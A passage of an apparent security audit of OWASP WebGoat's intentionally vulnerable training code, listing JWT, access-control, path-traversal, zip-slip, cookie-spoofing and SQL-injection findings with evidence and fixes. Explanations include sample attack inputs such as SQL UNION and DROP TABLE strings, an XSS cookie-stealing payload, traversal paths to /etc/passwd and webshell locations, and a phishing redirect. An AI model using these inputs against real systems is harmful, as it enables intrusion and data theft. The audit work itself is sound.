- **Explanation**: Refresh tokens are stored in a single global list with no association to the user they were issued for, while the user for whom new tokens are minted is taken solely from the presented (possibly expired, see above) JWT. Consequently, an attacker holding any one valid refresh token combined with any expired/leaked JWT of another user can have the server issue new tokens for that other user. The refresh token also never expires and lives in a static, unbounded in-memory list, which additionally grows unboundedly (memory exhaustion).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, low-entropy JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is drawn from a fixed set of only five dictionary words, hard-coded in the source. An attacker can trivially brute-force the HMAC-SHA256 secret by testing these five (or common wordlist) candidates against any issued token. Once the secret is known, the attacker can forge arbitrary tokens — e.g., setting `username` to `WebGoat` (or `Role` to `Administrator`) — and pass verification at line 63, completely bypassing authentication and escalating privileges. A cryptographically random, per-deployment secret stored outside the code should be used instead.

### [LOW] Secret key selected with non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not cryptographically secure and is predictable from a few observed outputs. Because the secret is chosen at class-load time from a tiny pool, an attacker who can issue a handful of token requests and observe server restarts/timing can narrow down or predict the selected secret, further facilitating key recovery and token forgery. `java.security.SecureRandom` should be used for any security-relevant randomness.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The signing key is a hardcoded, publicly known value ("victory" merely Base64-encoded, which is an encoding, not encryption) declared in a `public static final` field. Anyone with access to the source (or who guesses the weak secret) can forge arbitrary tokens. Critically, this defeats the entire access-control model of the endpoint: an attacker can mint a token with `admin: true` (line 202 checks `claims.get("admin")`) and invoke `POST /JWT/votings` (`resetVotes`) to reset votes, or forge any `user` claim to pass the `validUsers.contains(user)` checks in `getVotes` (line 144) and `vote` (line 180), fully bypassing authentication and authorization.

### [LOW] JWT cookie missing HttpOnly and Secure flags and has no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is added without `HttpOnly`, `Secure`, or `Path` attributes. Any XSS in the application (or an injected script) can read the authentication token via `document.cookie`, and the cookie will also be sent over plaintext HTTP, enabling interception. Additionally, the token itself is built at line 112–119 with an issued-at date 10 days in the future and no `exp` claim, so a stolen token never expires server-side, making token theft permanent until the key is rotated.

### [LOW] Token never expires (no `exp` claim, `iat` set in the future)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The issued JWT contains no `exp` (or `nbf`) claim, so jjwt's parser will accept it indefinitely — there is no server-side revocation either. Combined with the weak hardcoded signing key, an attacker who obtains or forges a token retains valid, non-expiring access to the voting API. Setting `iat` to a date 10 days in the future is also incorrect usage of the claim.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via attacker-controlled JWT `kid` header leading to key-forgery / authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes from the JWT header, which is fully controlled by the attacker before the signature is verified. It is concatenated directly into a SQL query executed with `createStatement().executeQuery(...)`. An attacker submits a token whose `kid` header contains SQL injection (e.g., a UNION SELECT or subquery returning a key value they know, or `x' UNION SELECT '<base64-key>' -- `), causing `resolveSigningKeyBytes` to return an attacker-chosen signing key. The token is then signed with that key and passes verification, after which the code trusts the `username` claim to make an authorization decision (`"Tom".equals(username)` grants the delete/reset-votes action). This yields a complete authentication/authorization bypass — the attacker forges arbitrary JWT claims — plus arbitrary SQL injection against the `jwt_keys` table (and potentially more, depending on DB permissions, e.g., error-based data exfiltration). The fix is to use a `PreparedStatement` with a bound `?` parameter and to validate/allow-list the `kid` value.

### [LOW] SQL error message reflected to the user
- **File**: `src/main/java/org/owasp/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message is returned in the HTTP response. Since the query contains attacker input (the `kid` header), database error details (schema names, query fragments, driver information) can be used by an attacker to refine SQL injection payloads via error-based techniques. Errors should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Cleartext credentials written to log files (Sensitive Information in Logs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The constructor generates the Admin password and writes it — merely Base64-encoded, which is trivially reversible (`echo <value> | base64 -d`) — into the application log at INFO level. Any attacker who can read the application's logs (log aggregation systems, shared hosting, support staff, CI logs, log-injection attacks that exfiltrate log content) can decode it and recover the Admin credential. That credential is then accepted verbatim by the `/LogSpoofing/log-bleeding` endpoint (line 43), so log access directly translates into bypassing the password check for this controller. Secrets must never be logged, even encoded; this is a genuine credential-exposure weakness regardless of the file's lesson context.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML/JavaScript Injection in Attack Result Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```
      username = username.replace("\n", "<br/>");
      if (username.contains("<p>") || username.contains("<div>")) {
        return failed(this).output("Try to think of something simple ").build();
      }
      if (username.indexOf("<br/>") < username.indexOf("admin")) {
        return success(this).output(username).build();
      }
```
- **Explanation**: The user-controlled `username` parameter is echoed back in the `output()` field of the `AttackResult` after only two weak transformations: newlines are converted to the HTML tag `<br/>` (confirming the output is consumed and rendered as HTML by the client), and only the literal substrings `<p>` and `<div>` are blocked. No HTML entity encoding is applied. An attacker can supply a payload such as `<img src=x onerror=alert(document.cookie)>admin` or `<script>...</script>` which passes both checks (it contains neither `<p>` nor `<div>`) and is returned verbatim in the JSON response. When the client-side code inserts this feedback into the DOM (e.g., via `innerHTML`), the injected script executes in the victim's session. Since the value can be delivered via a crafted POST form/link that auto-submits, an attacker can target an authenticated user of the application and perform actions or steal data in their session. Proper output encoding (HTML entity encoding of all user input before reflection) should be applied instead of the ad-hoc tag blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password-derived hash with predictable static salt exposed via getter (insecure credential storage / sensitive data exposure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt), CWE-916 (Use of Password Hash With Insufficient Computational Effort), CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: The class computes a SHA-256 hash over `password + passwordSalt + username` using a static, predictable salt (and the username, which is also known). Because SHA-256 is a fast hash with no key stretching (no bcrypt/PBKDF2/Argon2), an attacker who obtains any `userHash` value — which is stored in the object and exposed by the Lombok `@Getter` on line 12/18, so it will be serialized in any response that renders `DisplayUser` for "admins to view user attributes" — can mount a fast offline dictionary/brute-force attack to recover the plaintext password. The static salt additionally allows precomputed/rainbow-table attacks across all users sharing that salt. Impact: credential compromise of user accounts from a leaked hash, violating password-storage best practices and leaking sensitive credential material through the display object.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-88`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
```
- **Explanation**: The `addUser` endpoint persists an arbitrary `User` object from the request body without any authentication/authorization check. There is no verification of the caller's identity or role (unlike `usersFixed`, which at least checks `currentUser.isAdmin()`). Any unauthenticated or low-privileged user who can reach `/access-control/users` (or `/access-control/users-admin-fix`) can POST a JSON user object directly to the repository. Since the `User` entity is bound wholesale via `@RequestBody`, the attacker also controls every field, including an admin/role flag if present on the entity, allowing privilege escalation by creating an administrator account.

### [MEDIUM] Exposure of user credentials (password hashes with salt) via unauthenticated user-list endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
```
- **Explanation**: Both user-list endpoints expose `DisplayUser` objects constructed from the full `User` entities combined with the password salt (`PASSWORD_SALT_SIMPLE`), meaning password hashes and their salts are handed to any caller. Neither endpoint performs any role check — the access-controlled variant (`usersFixed`) exists but is a separate endpoint, leaving the original endpoints wide open. An attacker can enumerate all users and retrieve salted password hashes, enabling offline dictionary/brute-force cracking of user credentials. Additionally, the salts are hardcoded constants (`PASSWORD_SALT_SIMPLE`/`PASSWORD_SALT_ADMIN` imported from `MissingFunctionAC`), so all hashes share a predictable salt, drastically reducing the cost of precomputed/rainbow-table attacks and mass cracking.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist of trusted origins. An attacker can craft a link such as `GET /OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `url=//evil.example.com`) that, when clicked by a victim, causes the server to issue a 302 redirect to the attacker-controlled site. Because the redirect originates from a trusted host, this can be abused for phishing, credential harvesting, and to lend legitimacy to malicious links (e.g., in OAuth/token flows or email lures). Even though the vulnerability is intentional for the WebGoat lesson, the endpoint is a live, exploitable open redirect reachable by any unauthenticated user, so it should be gated/scoped to the lesson context in a production deployment.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via user-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter, which is fully attacker-controlled, is passed unsanitized to `execute(...)` in `ProfileUploadBase`, where it is used as the filename under the user's profile directory (e.g., `new File(webGoatHomeDirectory, fullName)`). An attacker can supply traversal sequences such as `../../../../../etc/passwd`-style paths (or on Windows `..\..\webgoat\...`) in `fullName` to write the uploaded file to arbitrary locations reachable by the server process, overwriting existing files (e.g., configuration files, cron scripts) and achieving remote code execution or persistence. The endpoint also accepts any content type (`consumes = ALL_VALUE`) and performs no filename canonicalization or containment check in this controller, so the traversal payload in the multipart field is passed straight through. Impact: arbitrary file write outside the intended upload directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is fully attacker-controlled and is passed unsanitized as a path component to `new File(uploadDirectory, fullName)`. A request with `fullName=../../../etc/passwd` (or `..\..\..\windows\...` on Windows) escapes the per-user upload directory, so `createNewFile()`/`FileCopyUtils.copy()` create or overwrite arbitrary files with attacker-supplied content anywhere the WebGoat process has write permissions (e.g., overwriting configuration files, cron jobs, SSH keys, or application artifacts leading to remote code execution). The `attemptWasMade()` check at line 55 only compares canonical paths to decide whether the *lesson goal* was achieved — it does not block the write, which has already happened at line 53 before any check occurs. The same issue applies to `cleanupAndCreateDirectoryForUser` (line 70), where `username` is concatenated into the path without validation, allowing directory traversal if that parameter is ever attacker-influenced.

### [LOW] Extension allow-list is bypassed when serving profile picture
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:107-113`
- **CWE**: CWE-20
- **Evidence**:
```java
return Arrays.stream(profileDirectoryFiles)
    .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
    .findFirst()
    .map(
        file -> {
          try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
            return Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(inputStream));
```
- **Explanation**: The stream filter restricts the selection to files with `jpg`/`png` extensions, but the file actually opened and returned is `profileDirectoryFiles[0]` — the first entry in the directory — ignoring the filtered element. Any file uploaded into the user's directory (the upload endpoint at line 53 imposes no extension restriction) is served back with `Content-Type: image/jpeg` regardless of its type. An attacker can plant arbitrary content in another user's upload directory (e.g., via the path-traversal write above targeting `PathTraversal/<victim>/x.jpg`), and that content will be served to the victim when their profile picture is rendered, defeating the extension-based control the code intends to enforce.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via bypassable blacklist sanitization ("../" stripped once)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (also CWE-184, incomplete list of disallowed inputs)
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only mitigation applied to the user-controlled `fullNameFix` parameter (which is passed on as the filename/path under the WebGoat home directory by `ProfileUploadBase.execute`) is a single, non-iterative removal of the literal string `"../"`. This blacklist approach is trivially bypassable:

  1. **Nested traversal sequences**: an input such as `....//....//etc/passwd` becomes `../../etc/passwd` after the single `replace("../", "")` pass, because removing the inner `../` characters from `....//` re-forms `../`.
  2. **Absolute paths**: if the base class resolves against the supplied name, supplying an absolute path like `/tmp/evil` may bypass the check entirely since it contains no `../` at all.

  An attacker can therefore upload a file to arbitrary locations writable by the WebGoat process (e.g. `../../webapps/shell.jsp`, cron directories, or overwrite configuration files), resulting in remote code execution or arbitrary file write. The correct fix is to canonicalize the path (`Path.normalize()`) and verify the resolved path is still contained within the intended upload directory, rather than stripping known traversal tokens.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in profile picture retrieval via URL-encoding blacklist bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

  if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
    return ResponseEntity.ok()
        .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
        .body(FileCopyUtils.copyToByteArray(catPicture));
  }
```
- **Explanation**: The only defense is a denylist check performed on the *raw* query string (`getQueryString()`), rejecting literal `..` and `/`. The attacker-controlled `id` parameter is then retrieved with `request.getParameter("id")`, which performs URL decoding, and is concatenated directly into `new File(catPicturesDirectory, id + ".jpg")` without any canonicalization or base-directory containment check. An attacker bypasses the filter by percent-encoding the payload, e.g. `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg`, which passes the raw-string check (`%2e%2e` contains no literal `..` or `/`) but decodes to `../../path-traversal-secret.jpg` before being used in the `File` constructor. The resolved file is read with `FileCopyUtils.copyToByteArray` and its full contents are returned in the HTTP response, allowing arbitrary file read anywhere the process has permissions (e.g. `..%2f..%2f..%2f..%2fetc%2fpasswd`, since `.jpg` is appended only if the target has no extension trick — and the secret-file branch returns contents of any file whose name matches). Additionally, when the crafted file does not exist (lines 114-118), the response body contains `catPicture.getParentFile().listFiles()`, which for a traversal path discloses a full directory listing of an arbitrary directory outside the intended one, amplifying the information-disclosure impact.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name is taken verbatim from the archive and concatenated with the temporary upload directory without any validation or canonicalization. An attacker uploads a crafted ZIP containing an entry named e.g. `../../../../../../etc/cron.d/pwn` (or on Windows `..\..\webapps\app\shell.jsp`). `new File(tmpZipDir, entryName)` resolves the `..` segments, so `Files.copy` writes attacker-controlled bytes outside the intended directory, overwriting arbitrary files writable by the application user (e.g., configuration files, cron jobs, JSP/webshell locations), which commonly leads to remote code execution.

### [MEDIUM] Path traversal via attacker-controlled original filename on upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The uploaded file is stored using `file.getOriginalFilename()`, which is fully attacker-controlled (a raw multipart request can set it to any value, e.g. `../../../etc/pwned.zip` — note the `.zip` suffix check on line 58 is also trivially satisfied). `Files.resolve` honors `..` segments, so the file bytes are written to an arbitrary path relative to the temp directory instead of the intended sandbox, overwriting files outside the user's upload directory.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable session cookie (no integrity check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-287
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The `spoof_auth` cookie value is fully client-controlled. The authentication decision is made solely by decoding the cookie value and checking the resulting username against a known user list — there is no signature, MAC, or server-side session validation tying the cookie to an authenticated login. An attacker who obtains or guesses the reversible encoding used by `EncDec` can craft a cookie for any user (here, user `tom`) and be treated as that user without ever knowing their password. If `EncDec` uses a plain reversible encoding (e.g., Base64), the cookie can be forged trivially by any client.

### [LOW] Reflected internal exception message to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: A client-supplied cookie value is passed to `EncDec.decode`, and any resulting exception message is returned verbatim in the response output. Depending on the decoder implementation, this can expose internal details (encoder internals, class names, stack-related messages) that aid an attacker in crafting a valid forged cookie and understanding the encoding scheme.

### [LOW] Hardcoded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: User credentials, including an `admin` account, are hardcoded in source code in plaintext. Anyone with access to the source or the compiled artifact can extract valid usernames and passwords and authenticate to this endpoint directly (e.g., as `admin`), bypassing the intended lesson flow. Credentials should be stored externally and hashed.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Forgeable "signed" cookie — reversible encoding without salt verification (broken authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327 (Use of a Broken or Risky Cryptographic Primitive)
- **Evidence**:
```
  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The scheme is presented as a "salted" encoding protecting a session cookie, but the salt is never actually verified during decoding — the last 10 characters are blindly stripped (`substring(0, decoded.length() - SALT.length())`). The salt is only appended *before* the reversal on encode, so an attacker who wants an arbitrary value `V` to survive decoding simply crafts: `base64(hex(reverse(V + "AAAAAAAAAA")))` — using any 10 filler characters in place of the unknown salt. The `decode()` call reverses the string and discards the filler, returning exactly `V`. No knowledge of `SALT` is required, so the transformation is fully forgeable. Combined with the fact that the whole scheme is plain obfuscation (reversal + hex + base64, no key, no MAC), any attacker can forge an arbitrary cookie value (e.g., an admin/session identifier in the spoof-cookie lesson), completely bypassing the integrity the salt was intended to provide. Additionally, `SALT` is generated with `RandomStringUtils.randomAlphabetic(10)`, which is not cryptographically secure and is regenerated per JVM start — but this is moot since the salt is never checked anyway. Impact: cookie value forgery leading to authentication/authorization bypass wherever the decoded cookie is trusted.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

return executeSqlInjection(connection, query, usedUnion);
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The HTTP request parameter `userid_6a` (bound at line 44 via `@RequestParam`) is concatenated directly into a SQL `SELECT` statement and executed with `statement.executeQuery()` (line 72) — no parameterized statement or sanitization is applied. An attacker can close the quote and inject arbitrary SQL, e.g. `x' UNION SELECT userid, user_name, password, cookie, cookie, cookie, userid FROM user_system_data --`, to extract the contents of other tables (including credential data), or modify the query structure to dump arbitrary data from the database. The `unionQueryChecker` (line 64–66) merely detects whether a UNION was used to select a different success message; it does not block the injection. Error messages and the original query are reflected back to the user (lines 59, 77, 90, 105), which additionally enables SQL error-based enumeration.

Note: this is an intentionally vulnerable lesson endpoint in OWASP WebGoat (the comment on line 46 even documents the expected attack payload), so the weakness is by design for training purposes — but it is a genuine, exploitable SQL injection if deployed outside the isolated training context.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in WHERE clause
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameter `action_string` (bound via `@RequestParam` on `POST /SqlInjection/attack10`) is concatenated directly into the SQL statement and executed with a `Statement` instead of a parameterized `PreparedStatement`. An attacker can submit a payload such as `x%' OR '1'='1` to dump the entire `access_log` table, or `x'; DROP TABLE access_log; --` (depending on the underlying HSQLDB/DBMS multi-statement support) to destroy the table — which is exactly the lesson's "success" condition. Beyond the intended lesson behavior, this endpoint allows arbitrary read of database contents and denial of service against the shared lesson database, because no input validation or parameterization is applied. The fix is to use a `PreparedStatement` with a `?` placeholder for the LIKE pattern.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation in prepared statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL query string, while only `login_count` is bound as a parameter. Because `accountName` is attacker-controlled and unsanitized, an attacker can inject arbitrary SQL after the `userid=` clause. For example, submitting `userid=1 or 1=1` (or a `UNION SELECT` payload) alters the query logic, allowing authentication-bypass-style logic changes, extraction of arbitrary rows from `user_data` (the lesson itself requires returning ≥6 rows to "succeed"), and potentially stacked/DBMS-specific payloads depending on the driver. The use of `PreparedStatement` is ineffective here because the injection happens before parameterization. The results of the injected query are returned to the attacker in the response output (`SqlInjectionLesson5a.writeTable(results, ...)`), making this an exploitable data-exfiltration vector against the application's database.

### [LOW] Reflected user input and raw exception messages in error output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(
        sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: Raw `SQLException` messages are returned to the client, disclosing database internals (table names, driver/DBMS version, SQL syntax details) that help an attacker refine the SQL injection payloads above. Additionally, attacker-supplied `login_count` is echoed back into the response without output encoding; if the consuming frontend renders the `output` field as HTML, this enables reflected content injection (XSS) in the error paths (lines 56–61, 82, 97, 104, 114).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
